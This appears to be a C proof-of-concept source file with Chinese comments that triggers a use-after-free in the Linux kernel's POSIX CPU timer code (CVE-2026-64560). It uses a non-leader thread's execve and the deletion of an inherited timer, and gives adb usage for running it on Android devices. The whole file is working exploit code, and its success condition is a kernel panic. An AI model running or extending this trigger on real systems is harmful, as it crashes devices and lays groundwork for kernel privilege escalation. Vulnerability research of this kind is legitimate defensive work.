/* cve_2026_64560_race.c —— CVE-2026-64560 纯触发探针 v2（不写原语、不做堆风水）
 *
 * 机理（4.14 代码形态，kernel/time/posix-cpu-timers.c:370）：
 *   posix_cpu_timer_del() 用缓存的 timer->it.cpu.task（旧 leader）去 lock_task_sighand()。
 *   「非 leader 线程 execve()」会在 de_thread() 里杀掉旧 leader、换掉 sighand；
 *   之后对该 timer 调 timer_delete() 时 lock_task_sighand() 返回 NULL，
 *   list_del() 被跳过 ⇒ timer 对象被释放，但节点仍挂在 signal->cpu_timers 上（UAF）。
 *
 * v2 的关键改进（v1 只做并发，窗口几乎打不到）：
 *   1) 在**exec 之前**创建并 arm 一个 CLOCK_PROCESS_CPUTIME_ID 定时器；
 *   2) 把它的 timer_t 编号通过 argv 传给 exec 后的新映像（exec 会继承该定时器）；
 *   3) 新映像里对该编号（及邻近编号）调 timer_delete() —— 此时旧 leader 已死，
 *      正是触发 `sighand == NULL` 分支的时机；
 *   4) 随后再 arm 一个 CPU 定时器并烧 CPU，逼 run_posix_cpu_timers() 遍历被污染的队列。
 *
 * 判读：内核 panic/重启 ⇒ 命中；跑完 "done" 且设备正常 ⇒ 未命中（调参数再试）。
 *
 * 用法：
 *   adb shell 'cd /data/local/tmp && ./cve_64560'
 *   adb shell 'cd /data/local/tmp && ROUNDS=300 CHILDREN=8 ./cve_64560'
 *   adb shell 'cd /data/local/tmp && ./cve_64560 --helper 3   # 内部使用'
 */
#define _GNU_SOURCE
#include <errno.h>
#include <pthread.h>
#include <signal.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <time.h>
#include <unistd.h>
#include <sys/wait.h>

static char g_self[256];

static void burn_cpu_ms(int ms) {
    struct timespec t0, t;
    clock_gettime(CLOCK_MONOTONIC, &t0);
    for (;;) {
        clock_gettime(CLOCK_MONOTONIC, &t);
        long el = (t.tv_sec - t0.tv_sec) * 1000 + (t.tv_nsec - t0.tv_nsec) / 1000000;
        if (el >= ms) break;
        __asm__ volatile("yield" ::: "memory");
    }
}

/* exec 后的新映像：删除继承来的定时器（旧 leader 已死 → sighand==NULL 分支），
 * 再 arm 一个新定时器并烧 CPU，逼 run_posix_cpu_timers() 遍历队列。 */
static int helper_main(long id0) {
    struct sigevent sev;
    memset(&sev, 0, sizeof(sev));
    sev.sigev_notify = SIGEV_NONE;

    /* 1) 触发：删掉继承来的（挂在已死 leader 上的）定时器 */
    (void)id0;
    for (long d = 1; d <= 256; d++) {          /* 两种编码都扫一遍 */
        timer_delete((timer_t)(unsigned long)d);
        timer_delete((timer_t)((unsigned long)d << 1));
    }

    /* 2) 放大：再 arm 一个 CPU 定时器 + 烧 CPU，走 run_posix_cpu_timers() */
    timer_t t = 0;
    if (timer_create(CLOCK_PROCESS_CPUTIME_ID, &sev, &t) == 0) {
        struct itimerspec its;
        memset(&its, 0, sizeof(its));
        its.it_value.tv_nsec = 1000;
        timer_settime(t, 0, &its, NULL);
    }
    burn_cpu_ms(300);
    if (t) timer_delete(t);
    return 0;
}

struct exec_arg { long id; };

static void *exec_thread(void *arg) {
    long id = ((struct exec_arg *)arg)->id;
    char idbuf[32];
    snprintf(idbuf, sizeof(idbuf), "%ld", id);
    char *argv[] = { g_self, (char *)"--helper", idbuf, NULL };
    char *envp[] = { NULL };
    execve(g_self, argv, envp);       /* 非 leader 线程 exec ⇒ de_thread() */
    _exit(111);
}

/* 一个子进程：先建/arm 进程级 CPU 定时器，再让非 leader 线程 exec 自己 */
static int child_attempt(void) {
    struct sigevent sev;
    memset(&sev, 0, sizeof(sev));
    sev.sigev_notify = SIGEV_NONE;

    timer_t t;
    if (timer_create(CLOCK_PROCESS_CPUTIME_ID, &sev, &t) != 0) _exit(112);
    struct itimerspec its;
    memset(&its, 0, sizeof(its));
    its.it_value.tv_nsec = 1000;              /* 1us 后到期，尽快入队 */
    its.it_interval.tv_nsec = 1000;
    timer_settime(t, 0, &its, NULL);

    /* timer_t 在 4.14 里是 (id<<1) 的形式，反推编号传下去 */
    long id = ((unsigned long)t) >> 1;

    pthread_t th;
    struct exec_arg a = { .id = id };
    if (pthread_create(&th, NULL, exec_thread, &a) != 0) _exit(113);

    /* exec 会杀掉本线程组其它线程；走到这里是 exec 失败 */
    for (;;) pause();
}

int main(int argc, char **argv) {
    if (argc > 1 && strcmp(argv[1], "--helper") == 0)
        return helper_main(argc > 2 ? atol(argv[2]) : 1);

    ssize_t n = readlink("/proc/self/exe", g_self, sizeof(g_self) - 1);
    if (n <= 0) snprintf(g_self, sizeof(g_self), "%s", "/data/local/tmp/cve_64560");
    else g_self[n] = 0;

    int rounds   = getenv("ROUNDS")   ? atoi(getenv("ROUNDS"))   : 100;
    int children = getenv("CHILDREN") ? atoi(getenv("CHILDREN")) : 8;

    fprintf(stderr, "[64560] self=%s rounds=%d children=%d\n", g_self, rounds, children);

    for (int r = 0; r < rounds; r++) {
        pid_t pids[64];
        if (children > 64) children = 64;
        for (int c = 0; c < children; c++) {
            pid_t pid = fork();
            if (pid == 0) child_attempt();
            pids[c] = pid;
        }
        for (int c = 0; c < children; c++)
            if (pids[c] > 0) waitpid(pids[c], NULL, 0);
        if ((r % 20) == 0)
            fprintf(stderr, "[64560] round %d/%d alive\n", r, rounds);
    }
    fprintf(stderr, "[64560] done, no observable crash\n");
    return 0;
}
